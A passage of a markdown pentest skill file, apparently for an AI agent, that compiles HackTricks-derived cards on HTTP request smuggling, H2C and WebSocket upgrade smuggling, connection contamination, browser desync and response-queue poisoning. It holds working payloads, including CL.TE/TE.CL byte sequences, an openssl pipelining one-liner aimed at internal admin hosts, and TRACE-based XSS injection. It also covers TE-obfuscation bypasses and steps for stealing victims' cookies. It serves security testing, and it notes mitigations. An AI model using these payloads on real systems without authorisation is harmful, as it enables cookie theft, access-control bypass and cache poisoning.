Frontend reads Content-Length: 13 -> sends all. Backend reads Transfer-Encoding -> sees chunk "0" = end -> "SMUGGLED" left in buffer -> next user's request poisoned.

---

## Related sec-88 references (left in place, not dismantled)

- `~/.claude/skills/sec-88/references/web-modern-session-defense.md`


# ═══ Technique cards (folded from methodology/cards/vuln) ═══

This skill now covers the full HTTP desync family — classic CL/TE request smuggling, HTTP/2 downgrade and Upgrade-tunnel variants, connection-state/routing abuse, browser-powered client-side desync, and response-queue poisoning — spanning detection, safe self-paired PoC, cache-poisoning/auth-bypass chains, and reporting.

**Grouped card index** (scan this first; each `### ▸` card sits below with full HackTricks-derived detail):

- **Request-side parser desync (the core)**
  - *HTTP Request Smuggling / HTTP Desync* — CL.TE/TE.CL/TE.TE plus the modern exotics (CL.0, TE.0, 0.CL, funky chunks, Vert.x/Pingora, TRACE desync).
- **HTTP/2 boundary attacks**
  - *HTTP/2 Downgrade Request Smuggling* — H2.CL/H2.TE/H2.0, CRLF + header-name + pseudo-header injection at the h2→h1 rewrite.
  - *Upgrade Header Smuggling (H2C & WebSocket)* — tunnelling past the proxy via `Upgrade: h2c` / WebSocket to reach shielded internal paths.
- **Connection-state & routing (no CL/TE needed)**
  - *HTTP Connection-State Request Smuggling* — first-request routing/validation reuse → internal vhosts/admin.
  - *HTTP Connection Contamination* — H2/H3 coalescing mis-routes a request into a sibling origin's context.
  - *Browser HTTP Request Smuggling* — client-side desync driven by the victim's own browser (browser-emittable syntax only).
- **Response-side desync**
  - *HTTP Response Smuggling / Desync* — two-request response-queue poisoning to steal Set-Cookie or inject responses.

**Overlap & dedup (nothing is deleted — this only guides reading):**
- *HTTP Request Smuggling / HTTP Desync* overlaps Part 1–2 (CL.TE/TE.CL/H2.*). Treat Part 2's MASTER WORKFLOW as **primary** for methodology/safe-PoC discipline; treat the card as **supplementary/broader** for payload variants — it is strictly updated, so go there for CL.0/TE.0/0.CL/funky-chunk/Pingora gadgets.
- *HTTP/2 Downgrade* is broader than Step 4; use it as **primary** for H2 frame-level gadgets.
- *Browser HTTP Request Smuggling* expands Step 8 (CSD); card is **primary** for browser-only constraints.
- The two connection-state cards and *Upgrade/H2C* and *Response Smuggling* are **net-new** (not in the original parts) — no dedup needed.

## Cross-references (full text lives in the sibling skill)

- `abusing-hop-by-hop-headers.md` — primary home: `special-http-headers` skill
- `crlf-0d-0a.md` — primary home: `crlf` skill
- `proxy-waf-protections-bypass.md` — primary home: `waf-bypass` skill
- `special-http-headers.md` — primary home: `special-http-headers` skill

## Cards

<!-- card:browser-http-request-smuggling.md -->
### ▸ Browser HTTP Request Smuggling (Client-Side Desync)
*source: `methodology/cards/vuln/browser-http-request-smuggling.md`*

# Browser HTTP Request Smuggling (Client-Side Desync)

`pentesting-web/http-request-smuggling/browser-http-request-smuggling.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/http-request-smuggling/browser-http-request-smuggling.md)

> Browser-powered desynchronization uses a victim's own browser to place a misframed request on a persistent connection so a later request is parsed out of sync, constrained to browser-emittable syntax.

## Fire when you see (fingerprints)
- Server/intermediary reuses HTTP/1.1 or HTTP/2 connections across requests
- Endpoints that reflect input, cache responses, or reuse connections
- Reachable via browser navigation, Fetch, or form submission (no custom headers needed)
- Front-end path or method controls present that could be bypassed
- Connection-locked or otherwise stateful server behaviour


## Detection
- Confirm connection reuse: the crafted request must share the same HTTP/1.1 or HTTP/2 connection as a later victim request
- Distinguish real server-side desync from HTTP pipelining artifacts — repeat the test WITHOUT connection reuse
- Where applicable use the HTTP/2 nested-response technique to confirm
- Probe endpoints that reflect input / cache / reuse connections


## Exploitation
- Use only syntax a browser can emit via navigation, Fetch, or form submission
- Prefer primitives needing no custom headers: path confusion, query-string injection, body shaping through form-encoded POST
- Place a misframed request on a persistent connection so the subsequent request is interpreted out of sync
- Leverage connection-locked / stateful server behaviour to increase impact


## Escalation
- Cache poisoning
- Disclosure of front-end-injected headers
- Bypass of front-end path or method controls


## Bypasses
- Front-end path controls
- Front-end method controls


## Payloads
```
form-encoded POST body shaping to misframe a request
path-confusion and query-string-injection primitives (no custom headers)
```


## Notes
- Payload is constrained to browser-sendable syntax — classic obfuscations do NOT work from browser JS: unusual linear whitespace (LWS), duplicate Transfer-Encoding fields, and invalid Content-Length generally cannot be emitted
- Differs from classic FE/BE smuggling, which allows arbitrary header obfuscation


## Related
- Classic front-end/back-end HTTP request smuggling (CL.TE / TE.CL)
- Web cache poisoning
- HTTP/2 downgrade smuggling

---

<!-- card:h2c-smuggling.md -->
### ▸ Upgrade Header Smuggling (H2C & WebSocket Smuggling)
*source: `methodology/cards/vuln/h2c-smuggling.md`*

# Upgrade Header Smuggling (H2C & WebSocket Smuggling)

`pentesting-web/h2c-smuggling.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/h2c-smuggling.md)

> Abusing HTTP Upgrade handling so a reverse proxy stops managing individual requests and blindly tunnels bytes to the backend, bypassing proxy-enforced path routing, auth, and WAF rules.

## Fire when you see (fingerprints)
- Reverse proxy / CDN fronting a backend (proxy_pass, load balancer, edge gateway)
- Proxy forwards Upgrade and Connection headers to backend
- Backend speaks HTTP/2 cleartext (h2c) or exposes WebSocket endpoints
- Proxy software seen: HAProxy, Traefik, Nuster (forward relevant headers by default in tested configs)
- Public WebSocket API alongside internal/admin REST paths gated only at the frontend
- Proxy enforces path-based routing, auth, or WAF only during initial request processing


## Detection
- Send compliant H2C upgrade (Upgrade: h2c / HTTP2-Settings / Connection: Upgrade, HTTP2-Settings) and check if proxy tunnels subsequent HTTP/2 streams
- Also test noncompliant variant: Connection: Upgrade alone (omit HTTP2-Settings from Connection header) — some proxy/backend combos process it differently
- Run h2csmuggler against the proxy to confirm access to proxy-shielded paths
- WebSocket Scenario 1: send Upgrade with an invalid Sec-WebSocket-Version; if backend returns 426 but proxy still tunnels, connection is smuggleable
- WebSocket Scenario 2: POST to a health-check/SSRF-capable endpoint with Upgrade: websocket; if an upstream 101 response makes proxy treat client connection as upgraded, tunnel is open


## Exploitation
- H2C: negotiate HTTP/2-over-cleartext tunnel through the proxy, then issue HTTP/2 streams that reach backend paths directly, circumventing proxy path routing/auth/WAF
- proxy_pass path does NOT constrain access: connection defaults to the authority (http://backend:9999) regardless of configured subpath, so any internal path is reachable
- WebSocket Scenario 1: bad Sec-WebSocket-Version not validated by proxy -> proxy keeps TCP/TLS open after backend 426 -> client reaches internal REST API
- WebSocket Scenario 2: proxy upgrades on Upgrade header alone; backend fetches attacker resource returning 101, which NGINX mis-reads as upgrade confirmation -> tunnel to internal REST API


## Escalation
- Bypass frontend-only authentication and path restrictions -> reach internal/admin REST APIs
- Chain with internal service access once the tunnel is established


## Bypasses
- Circumvents proxy path-based routing, authentication, and WAF processing once H2C/WebSocket tunnel is established


## Payloads
```
Upgrade: h2c\r\nHTTP2-Settings: AAMAAABkAARAAAAAAAIAAAAA\r\nConnection: Upgrade, HTTP2-Settings
Noncompliant: Connection: Upgrade (without HTTP2-Settings token)
WebSocket S1: Upgrade request with incorrect Sec-WebSocket-Version
WebSocket S2: POST health-check + header Upgrade: websocket, backend upstream returns 101
```


## Tools
- h2csmuggler by BishopFox
- h2csmuggler by assetnote
- 0ang3el/websocket-smuggle labs (test both WebSocket scenarios)


## Notes
- AWS ALB/CLB, NGINX, Apache, Squid, Varnish, Kong, Envoy, Apache Traffic Server did NOT forward both headers by default in tested configs — but unsafe config can still pass them through, so test anyway
- WebSocket Scenario 1 reproduced with Varnish and Envoy 1.8.0; later Envoy changed upgrade mechanism — test each proxy rather than assuming
- WebSocket Scenario 2 additionally requires an SSRF-like endpoint whose upstream 101 response is relayed to the proxy
- NGINX-specific proxy_set_header Upgrade/Connection notes referenced in nginx.md


## Related
- network-services-pentesting/pentesting-web/nginx.md#proxy_set_header-upgrade-and-connection
- HTTP Request Smuggling
- SSRF

---

<!-- card:http-connection-contamination.md -->
### ▸ HTTP Connection Contamination
*source: `methodology/cards/vuln/http-connection-contamination.md`*

# HTTP Connection Contamination

`pentesting-web/http-connection-contamination.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/http-connection-contamination.md)

> James Kettle's technique where browser HTTP/2 (and HTTP/3) connection coalescing collides with reverse-proxy first-request routing, letting a request intended for one origin reach the wrong back end and inherit the other origin's security context.

## Fire when you see (fingerprints)
- Sibling origins sharing a reverse proxy, IP address, and a wildcard TLS cert (e.g. *.example.com)
- Reverse proxy that pins a connection to the back end chosen from its FIRST request (first-request routing)
- HTTP/2 enabled; HTTP/3 broadens applicability by dropping the same-IP requirement
- An exploitable behavior (e.g. reflected XSS) on one back end reachable when the connection is mis-routed


## Detection
- Use browser network tools or Wireshark to observe whether the browser coalesces cross-origin requests onto one connection
- Issue sequential cross-origin credentialed no-cors fetches to two subdomains and watch whether they share a connection
- Confirm the proxy does first-request routing (later requests follow the first request's back-end selection)
- Test HTTP/2 and HTTP/3 paths separately — H3 reuse rules widen the vulnerable configs


## Exploitation
- Coalesce a request meant for secure.example.com onto a connection pinned to the wordpress.example.com back end, so a vuln there (e.g. reflected XSS) executes in the secure origin's context
- With HTTP/3, a compromised server holding a wildcard cert could attack sibling origins without an active MITM position


## Escalation
- Cross-origin back-end confusion -> reflected XSS / other back-end vuln executing in a more sensitive sibling origin's security context


## Payloads
```
fetch("//sub1.hackxor.net/", { mode: "no-cors", credentials: "include" }).then(() => { fetch("//sub2.hackxor.net/", { mode: "no-cors", credentials: "include" }) })
```


## Tools
- Browser DevTools network panel
- Wireshark


## Notes
- Requires all conditions to coincide: cross-origin connection reuse + first-request routing + exploitable behavior on the mis-selected back end; shared IP or wildcard cert alone is insufficient
- Mitigation: avoid first-request routing — select and validate the upstream independently per request; treat broad wildcard certs and shared front ends as impact multipliers
- Historically rare/complex under HTTP/2; HTTP/3's broader reuse rules are why the design mistake warrants continued testing


## Related
- pentesting-web/http-request-smuggling/
- pentesting-web/cache-deception/

---

<!-- card:http-connection-request-smuggling.md -->
### ▸ HTTP Connection-State Request Smuggling (first-request routing/validation)
*source: `methodology/cards/vuln/http-connection-request-smuggling.md`*

# HTTP Connection-State Request Smuggling (first-request routing/validation)

`pentesting-web/http-connection-request-smuggling.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/http-connection-request-smuggling.md)

> A connection-state/routing flaw (not a CL.TE/TE.CL parser desync) where a front-end validates Host/:authority or picks a back-end pool only on the FIRST request of a TCP/TLS connection, then reuses that same connection for later requests with a different Host - an SSRF-like primitive to internal vhosts, admin panels and alternate tenants.

## Fire when you see (fingerprints)
- Reverse proxy / CDN / API gateway routing by Host (HTTP/1.1) or :authority (HTTP/2)
- Second request on a reused socket with a different Host returns a response that belongs to a DIFFERENT (internal) origin than a fresh-connection control
- Shared edge infra: multiple hostnames on one CDN/WAF/service-mesh, wildcard certs, Alt-Svc / HTTP/3 endpoints
- 421 Misdirected Request returned on a coalesced/reused connection (sign the server noticed but refused - good lead that validation is otherwise per-connection)
- Front-end forwards Upgrade: h2c and tunnels bytes after 101 Switching Protocols
- HTTP/2 supported even when not advertised (hidden h2, testable via ALPN override)


## Detection
- ALWAYS confirm against a fresh-connection control request - ordinary pipelining/reuse causes false positives
- HTTP/1.1 manual probe: pipeline two requests on one socket via openssl s_client, first Host allowed, second Host internal, see if 2nd response belongs to internal host
- HTTP/2 in Burp Repeater: enable Allow HTTP/2 ALPN override, send to allowed authority, reuse SAME tab/connection and change only :authority or path, then repeat 2nd request on a fresh connection as control
- A genuine issue shows a routing/authorization difference that exists ONLY on the reused connection
- Use HTTP Request Smuggler's connection-state probe


## Exploitation
- First-request Validation: Host whitelist enforced only on first request -> later requests on same connection reach internal-only vhosts/admin/debug routes
- First-request Routing: entire back-end connection pinned to a pool by the first request; later requests follow regardless of Host change
- Browser-powered abuse (2022-2025): victim opens attacker origin that terminates on the shared edge as the target; attacker causes victim browser to request the target (img/fetch/redirect); browser reuses/coalesces the existing HTTP/2 or HTTP/3 connection; if edge validated only the first request, the later request is routed/authorized with stale connection state
- h2c upgrade tunnelling: send Upgrade: h2c; after 101 the proxy stops inspecting and tunnels raw cleartext HTTP/2 to the internal service, bypassing front-end ACLs


## Escalation
- Internal virtual-host enumeration; reach admin panels / preview environments
- Combine with Host-header attacks: password-reset poisoning, cache poisoning on an internal/alternate vhost, vhost brute forcing
- Chain with client-side desync / browser-assisted queue poisoning
- HTTP/2-downgrade gadgets as a second primitive to poison a shared back-end connection


## Bypasses
- No CL/TE ambiguity required - the dangerous behavior is the routing/authz decision being cached per connection
- Bypasses edge Host allowlists and front-end ACLs
- HTTP/2 ORIGIN frames expand which authorities are reusable, so 'same IP' is no longer required for coalescing


## Payloads
```
GET / HTTP/1.1\r\nHost: public.example\r\n\r\nGET /admin HTTP/1.1\r\nHost: internal-only.example (two requests, one connection)
printf 'GET / HTTP/1.1\r\nHost: public.example\r\nConnection: keep-alive\r\n\r\nGET /admin HTTP/1.1\r\nHost: internal.example\r\nConnection: close\r\n\r\n' | openssl s_client -quiet -connect target:443
GET / HTTP/1.1\r\nHost: public.example\r\nConnection: Upgrade, HTTP2-Settings\r\nUpgrade: h2c\r\nHTTP2-Settings: AAMAAABkAAQCAAAAAAIAAAAA
```


## Tools
- HTTP Request Smuggler (Burp) - connection-state probes, hidden-HTTP/2, browser-powered desync, parser-discrepancy detection
- http2smugl - HTTP/2->HTTP/1.1 downgrade smuggling
- smugglefuzz - Go downgrade smuggling scanner with customizable gadget lists
- h2cSmuggler - Upgrade: h2c ACL-bypass tunnelling


## Notes
- Reuse is mandatory: if the client/browser opens a new connection for the 2nd request the attack dies
- Coalescing preconditions: presented cert valid for both attacker and target hostname; same edge/overlapping IP set for classic H2; shared CDN/gateway/WAF/mesh/Alt-Svc
- Mitigations: re-validate Host/:authority on every request AND every HTTP/2 stream; separate internal/external certs & origin sets; return 421 on non-authoritative reused connection; strip/hard-code Upgrade: h2c at the edge


## Related
- http-request-smuggling/README.md (classic CL.TE/TE.CL desync)
- http-request-smuggling/request-smuggling-in-http-2-downgrades.md
- http-request-smuggling/browser-http-request-smuggling.md
- PortSwigger Host header attacks

---

<!-- card:http-request-smuggling.md -->
### ▸ HTTP Request Smuggling / HTTP Desync
*source: `methodology/cards/vuln/http-request-smuggling.md`*

# HTTP Request Smuggling / HTTP Desync

`pentesting-web/http-request-smuggling/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/http-request-smuggling/README.md)

> A front-end proxy and back-end server disagree on where one HTTP/1 request ends, letting an attacker inject bytes that are parsed as a second request and poison the next user's traffic.

## Fire when you see (fingerprints)
- Architecture with a front-end reverse proxy/load balancer/CDN in front of a distinct back-end origin (CL vs TE parsing can diverge)
- HTTP/1.1 with persistent connections (Connection: keep-alive) and connection reuse
- Timeout / long delay on crafted TE.CL or CL.TE timing probes vs fast baseline
- 400 Bad Request from back-end on ambiguous CL/TE requests, sometimes leaking server banner
- Server-header divergence on malformed Host (e.g. `Host: foo/bar` -> awselb/2.0 vs `Host : foo/bar` -> Microsoft-HTTPAPI/2.0) = hidden/visible discrepancy
- HTTP/2 front-end that downgrades to HTTP/1.1 upstream (H2.CL / H2.TE)
- Nginx proxy_pass using normalized vars like `http://backend$uri` (CRLF-powered desync sink)
- Reverse proxy that enters tunnel mode on any Upgrade header, or Pingora-class TE-normalization fallback
- 505 HTTP Version Not Supported appearing on a later victim request after a probe
- Front-end ACL that blocks /admin externally but back-end trusts proxied requests


## Detection
- Timing technique for CL.TE: send TE.CL-shaped probe whose back-end waits for CL bytes that never arrive -> delayed response
- Timing technique for TE.CL: send chunked body front-end forwards but back-end (CL) waits for more data -> delay
- Differential response analysis: send slightly varied CL/TE values, observe unexpected response deltas
- Burp HTTP Request Smuggler extension auto-tests ambiguous requests; connection-state probe spots first-request routing
- Generic cross-request contamination: record control/victim response, send trigger on SEPARATE connection, immediately re-send victim; reproducible change = broken request isolation
- Classification trick: embed `GET / HTTP/777` (expect 505) or a TRACE in the apparent body to reveal downstream parsing without pre-guessing class
- Clean-probe discipline: prefer RFC-compliant single-boundary requests so a second response is not just pipelining
- Protocol-ruler: use back-end max-header-length as a black-box ruler to detect FE rewriting/normalization even with no reflection
- Litmus tests to separate pipelining artifacts from real desync: disable HTTP/1 reuse (requestsPerConnection=1, pipeline=False) and re-test; HTTP/2 nested-response check; partial-requests probe; state probes
- smugglechunks scanner for funky-chunk probes; HTTP Garden to diff chunk parsers; smuggler.py / smugglefuzz / t-reqs fuzzer


## Exploitation
- CL.TE: front-end honors Content-Length, back-end honors Transfer-Encoding; bytes after back-end's terminating chunk start next request
- TE.CL: front-end honors TE (chunked), back-end honors CL; remaining bytes left queued as next request
- TE.TE: both support TE but one is tricked by obfuscation (xchunked, space/tab prefixes, duplicate TE, embedded newline) reducing to CL.TE/TE.CL
- CL.0: back-end ignores Content-Length (treats as 0) while front-end parses it
- TE.0: like CL.0 but using Transfer-Encoding (Google Cloud TE.0 mass vuln)
- 0.CL: front-end ignores CL, back-end waits for body; needs an early-response endpoint (e.g. IIS reserved names /con) to avoid deadlock; convert 0.CL -> CL.0 via double desync
- CL.CL alignment = normally no smuggling
- Funky chunks (chunk-line terminator ambiguities): TERM.EXT, EXT.TERM, TERM.SPILL/SPILL.TERM, overreads, TRAIL.TERM/TERM.TRAIL using bare \n, \rX, oversized-chunk spill, chunk extensions `e;foo=bar`
- CRLF-powered desync: URL-decoded %0d%0a copied into upstream HTTP/1 request (path, regex capture, query, cookie, custom header) becomes request splitting
- Werkzeug/Twisty-Python: break server mid-parse with Unicode while keep-alive keeps connection open, body becomes next request
- Hop-by-hop abuse: `Connection: Content-Length` to make proxy drop CL/TE
- Premature Upgrade passthrough (proxy tunnels before back-end 101) smuggles second request from trusted proxy IP
- Dangling-byte response-queue poisoning: smuggle inner request missing exactly one body byte so victim's first byte completes it, shifting response queue without the race


## Escalation
- Bypass front-end security controls / WAF: smuggle GET /admin past proxy that only inspects outer request
- Capture other users' requests by appending a smuggled POST whose last (reflected) parameter stores the victim's subsequent request (stops at first & delimiter)
- Reveal front-end request rewriting: reflect injected headers (X-Forwarded-For, auth/trust headers) via an echoed POST param
- Reflected XSS via normally-unreachable headers (e.g. User-Agent), no victim interaction needed; HTTP/0.9 trick to bypass text/plain content-type
- On-site redirect abuse: smuggle Host: attacker.com so victim's JS fetch is redirected to attacker, serving malicious JS
- Web cache poisoning: replace cached /static/include.js with attacker content (chain with open redirect) = mass XSS; or DoS by caching wrong content
- Web cache deception: smuggle request fetching victim's /private/messages into a static cache entry attacker retrieves
- TRACE desync: smuggle HEAD then TRACE to reflect arbitrary bytes into HEAD body; extend to HTTP response splitting by crafting a valid nested HTTP response past the HEAD Content-Length -> cache poisoning
- Blind request-tunnelling disclosure with Expect: 100-continue (Nginx relays tunneled response), bypass FE-only ACLs
- Connection-locked smuggling: prove server-side bug via HTTP/2 nested response, then pivot to cache poison / header leak / control bypass for cross-user impact
- Path-only cache key (Pingora): Host-less key lets evil.com poison victim.com cache entry if Host reflected in redirect/CORS/HTML


## Bypasses
- Transfer-Encoding obfuscation: `xchunked`, trailing space `Transfer-Encoding : chunked`, tab `Transfer-Encoding:[tab]chunked`, leading space, `X: X\nTransfer-Encoding: chunked`, split header name
- Comma-separated TE list `identity, chunked` or duplicate TE headers not merged by proxy
- HTTP/1.0 + Transfer-Encoding (even value != chunked, e.g. `Transfer-Encoding: gzip`) forcing close-delimited fallback
- Content-Type: multipart/byteranges as CL.0 trigger (shared response-parser confusion); also test Location/Set-Cookie/Range/CONNECT in requests
- Dual-matching duplicate Content-Length (identical valid values) treated as no-body by one hop
- Vert.x partial header-name bug: `Content-Xength: 50` interpreted as Content-Length (use the typo ALONE, no real CL, or Netty 400s on duplicate)
- Single-header CRLF fallback -> add Transfer-Encoding: chunked while FE still honors CL for a CRLF-powered CL.TE
- In Burp Repeater disable `Update Content-Length` and `Normalize HTTP/1 line endings` so newline/CL gadgets survive


## Payloads
```
CL.TE: `Content-Length: 30` + `Transfer-Encoding: chunked` then `0\r\n\r\nGET /admin HTTP/1.1...`
TE.CL: `Content-Length: 4` + `Transfer-Encoding: chunked` then `2b\r\nGET /admin HTTP/1.1\r\nHost:..\r\n\r\na=x\r\n0\r\n\r\n`
TE.0 OOB: OPTIONS / with `Transfer-Encoding: chunked` and `50\r\nGET http://collaborator/ HTTP/1.1\r\nx: X\r\n0`
0.CL: `Content-Length:\n 7` with folded value + embedded `GET /404 HTTP/1.1`
Dual CL probe: two identical `Content-Length: 28` then `GET /x HTTP/5.1` (watch victim for 505)
Vert.x: `Content-Xength: 50` with no body
TERM.EXT: `2;\nxx\r\n45\r\n0\r\n\r\nGET /two...`
CRLF placement test: `GET /%0d%0a%0d%0a HTTP/1.1` vs `GET /%0d%0aHost:%20x%0d%0a%0d%0a HTTP/1.1`
Dangling-byte RQP: `Content-Type: multipart/byteranges;` + `Content-Length: 123` then inner `POST /smuggled` with `Content-Length: 1`
Upgrade passthrough: `Upgrade: anything` + `Content-Length: 0` then appended `GET /admin HTTP/1.1`
TRACE reflection: `TRACE / HTTP/1.1` with `XSS: <script>alert("TRACE")</script>`
```


## Tools
- Burp HTTP Request Smuggler (probes + connection-state probe)
- Burp AT CRLF-Powered Desync / Tunnelling skills
- HTTP Hacker (Burp BApp) for wire/framing visualization
- Turbo Intruder (requestsPerConnection / pipeline control)
- smuggler.py (gwen001 and defparam variants)
- smugglefuzz
- smugchunks (funky-chunk scanner)
- HTTP Garden (parser diffing)
- t-reqs-http-fuzzer (grammar-based)
- h2csmuggler
- SmugglingOrPipelining.bambda Repeater custom action


## Notes
- RFC 2616: if both Transfer-Encoding and Content-Length present, Content-Length MUST be ignored
- Attack and normal/victim requests MUST be on SEPARATE connections; same URL+params increases same-backend routing; load balancers may need many attempts
- Reuse-only effects are non-issues unless server-side desync is proven AND concrete impact attached (poisoned cache, leaked header, bypassed control)
- Visible-Hidden vs Hidden-Visible model (http1-must-die) detects differential parsing WAFs miss; AWS mitigations: routing.http.drop_invalid_header_fields.enabled + desync_mitigation_mode=strictest
- Emerging 2026 triggers: shared-parser confusion, CONNECT tunnel trailing-byte prefix, HTTP Terminator LLM-assisted trigger generation
- Pingora lesson: proxy that stops parsing early / normalizes TE differently / falls back to read-until-close = desync even without classic CL-TE
- Anomaly-driven discovery: log mixed text/binary, duplicated HTML, NUL-filled leaks, inline status lines, multiple responses to clean single requests


## Related
- pentesting-web/crlf-0d-0a.md (CRLF injection)
- abusing-hop-by-hop-headers.md
- special-http-headers.md (Expect: 100-continue)
- http-response-smuggling-desync.md
- http-connection-request-smuggling.md
- browser-http-request-smuggling.md
- request-smuggling-in-http-2-downgrades.md
- network-services-pentesting/8009-pentesting-apache-jserv-protocol-ajp.md (AJP smuggling)
- web cache poisoning / web cache deception
- AI/AI-Assisted-Fuzzing-and-Vulnerability-Discovery.md

---

<!-- card:http-response-smuggling-desync.md -->
### ▸ HTTP Response Smuggling / Desync
*source: `methodology/cards/vuln/http-response-smuggling-desync.md`*

# HTTP Response Smuggling / Desync

`pentesting-web/http-response-smuggling-desync.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/http-response-smuggling-desync.md)

> By sending two complete requests through a desync-vulnerable proxy, an attacker desynchronizes the proxy's response queue to steal a victim's response (e.g. Set-Cookie) or inject attacker-controlled responses to victims, enabling XSS, cache poisoning and web cache deception.

## Fire when you see (fingerprints)
- Front-end proxy / CDN in front of a backend (response-queue maintainer)
- HTTP/1.1 pipelining supported; HTTP/2->HTTP/1 downgrade path
- An endpoint reflecting a request value in the response body
- HEAD responses that carry Content-Length but no body
- TRACE reachable at backend (even if edge blocks it)
- CGI / FastCGI / uWSGI gateway converting backend output to HTTP
- Underlying HTTP request smuggling (CL.TE / TE.CL / H2.CL / H2.TE) present


## Detection
- Confirm an underlying request-smuggling primitive first
- Require a time-consuming smuggled request so the attacker's connection ends before it is processed (timing confirms real desync)
- Distinguish real server-side response-queue poisoning from client-side pipelining/connection-reuse artifacts: re-test with connection reuse disabled
- If PoC only works with requestsPerConnection>1 / Repeater groups over one socket, you've only desynced your client
- Retry over an HTTP/2 downgrade path and look for a nested HTTP/1 response inside a single response (real parser discrepancy)


## Exploitation
- Send 2 complete requests to desync the response queue (not 1.5 like request smuggling)
- Capture other users' requests: smuggle a final POST with a reflected parameter and large Content-Length so the victim's request appends after it and its response returns to the attacker
- Steal victim response (including Set-Cookie) when legit response is answered before the attacker's next request
- Multiple nested injections: one payload injects tens of responses desynchronising tens of users (also a DoS)
- HEAD desync: inject HEAD so the proxy expects a body length but backend sends only headers; the body is filled by the next (yellow) injected response
- Content confusion: control the body of the response the victim receives (HEAD sets Content-Type/Length) to cause XSS without the page being XSS-vulnerable
- TRACE as a reflection gadget: smuggle HEAD then TRACE with attacker headers; TRACE reflects the request (incl. proxy-added headers, downgraded start-line) as the HEAD response's missing body
- Response splitting: find a reflecting endpoint + known HEAD Content-Length to make the proxy emit a 100% attacker-crafted response
- Cache poisoning / web cache deception off the injected response


## Escalation
- Steal victim Set-Cookie / session from their response
- XSS in victim context without a vulnerable page (content confusion)
- Cache poisoning of arbitrary URLs with malicious response (attacker as the 'victim' controlling the cached URL)
- Web cache deception: cache victim's private information
- DoS by distributing tens of injected responses


## Bypasses
- Edge-blocked TRACE still reachable at backend via smuggling (hidden from front-end/WAF)
- HTTP/2->HTTP/1 downgrade reflects downgraded request line + injected proxy headers in TRACE body


## Payloads
```
GET / HTTP/1.1\r\nHost: target\r\nContent-Length: 150\r\n\r\nHEAD / HTTP/1.1\r\nHost: target\r\n\r\nTRACE / HTTP/1.1\r\nHost: target\r\nX-Pad: ...padding...\r\nX: <script>alert(1)</script>
```


## Tools
- Burp HTTP Request Smuggler (probe desync, chain to response stealing / cache poisoning)
- Gray-box differential fuzzing (finds request/response/CGI-response discrepancies from source)


## Notes
- Smuggled request must be slow to process so the attacker's own connection closes before the response is produced; otherwise the smuggled response is discarded as an error.
- 2024-2025: also test response TE.CL / dechunk-vs-length mismatches, response-order (wrong-request mapping) bugs, and CGI/FastCGI/uWSGI header leakage — not just HEAD-only tricks.
- Worth testing legacy methods (HEAD, TRACE) and response-rewriting intermediaries even when request-side smuggling checks look clean.


## Diagrams to review (not in text)
- `../images/image (1020).png` — Flow diagram showing attacker sends a request, the legit response meant for the victim is answered before the attacker's request, so the victim's response (with Set-Cookie) is delivered to the attacker. Look at the request/response ordering arrows.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1020).png
- `../images/image (719).png` — Second panel of the same response-stealing flow (attacker receives victim's response). Look at exact queue positions of blue/yellow messages.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (719).png
- `../images/image (1053).png` — Diagram: attacker payload ends with a final POST carrying a reflected parameter and a large Content-Length. Look at where the reflected param sits relative to the Content-Length boundary.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1053).png
- `../images/image (794).png` — Diagram: after the initial (blue) request is processed and the sleepy (yellow) one is in flight, the victim's next request is appended in the queue just after the reflected parameter. Look at the concatenation point.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (794).png
- `../images/image (1107).png` — Diagram: injected HEAD request structure in the smuggled payload. Look at the HEAD placement among the stacked requests.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1107).png
- `../images/image (999).png` — Diagram: after the blue response returns to the attacker, the victim's request is introduced into the queue behind the HEAD. Look at ordering.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (999).png
- `../images/image (735).png` — Diagram: victim receives the HEAD response (Content-Length set, no body) so the proxy waits and fills the body from the yellow injected response. Look at how the HEAD Content-Length maps to the following body bytes.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (735).png
- `../images/image (688).png` — Diagram: content-confusion request whose crafted HEAD Content-Type/Content-Length + body yields XSS in the victim. Look at the exact header/body the attacker sets.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (688).png
- `../images/image (614).png` — Diagram: cache-poisoning malicious request carrying the XSS payload. Look at the request layout targeting a cacheable URL.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (614).png
- `../images/image (566).png` — Diagram: malicious response delivered to the victim including the header that instructs the cache to store it. Look at which caching header is present.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (566).png
- `../images/image (991).png` — Diagram: web cache deception variant where victim information gets cached. Look at how the victim's private response is routed into the cache.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (991).png
- `../images/image (911).png` — Diagram: response-splitting exploit payload combining reflecting endpoint with a known HEAD Content-Length. Look at the byte boundaries producing a fully attacker-crafted response.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (911).png
- `../images/image (737).png` — Diagram: after the first request returns to the attacker, the victim's request is added into the queue (response-splitting step). Look at ordering.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (737).png
- `../images/image (356).png` — Diagram: victim receives HEAD response + the reflected content of the second request, sized to the HEAD Content-Length, forming a valid crafted response for the next victim. Look at the length-matching between reflected data and HEAD Content-Length.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (356).png


## Related
- http-request-smuggling/README.md
- http-request-smuggling/browser-http-request-smuggling.md
- Cache Poisoning / Web Cache Deception
- PortSwigger TRACE desync attack

---

<!-- card:request-smuggling-in-http-2-downgrades.md -->
### ▸ HTTP/2 Downgrade Request Smuggling
*source: `methodology/cards/vuln/request-smuggling-in-http-2-downgrades.md`*

# HTTP/2 Downgrade Request Smuggling

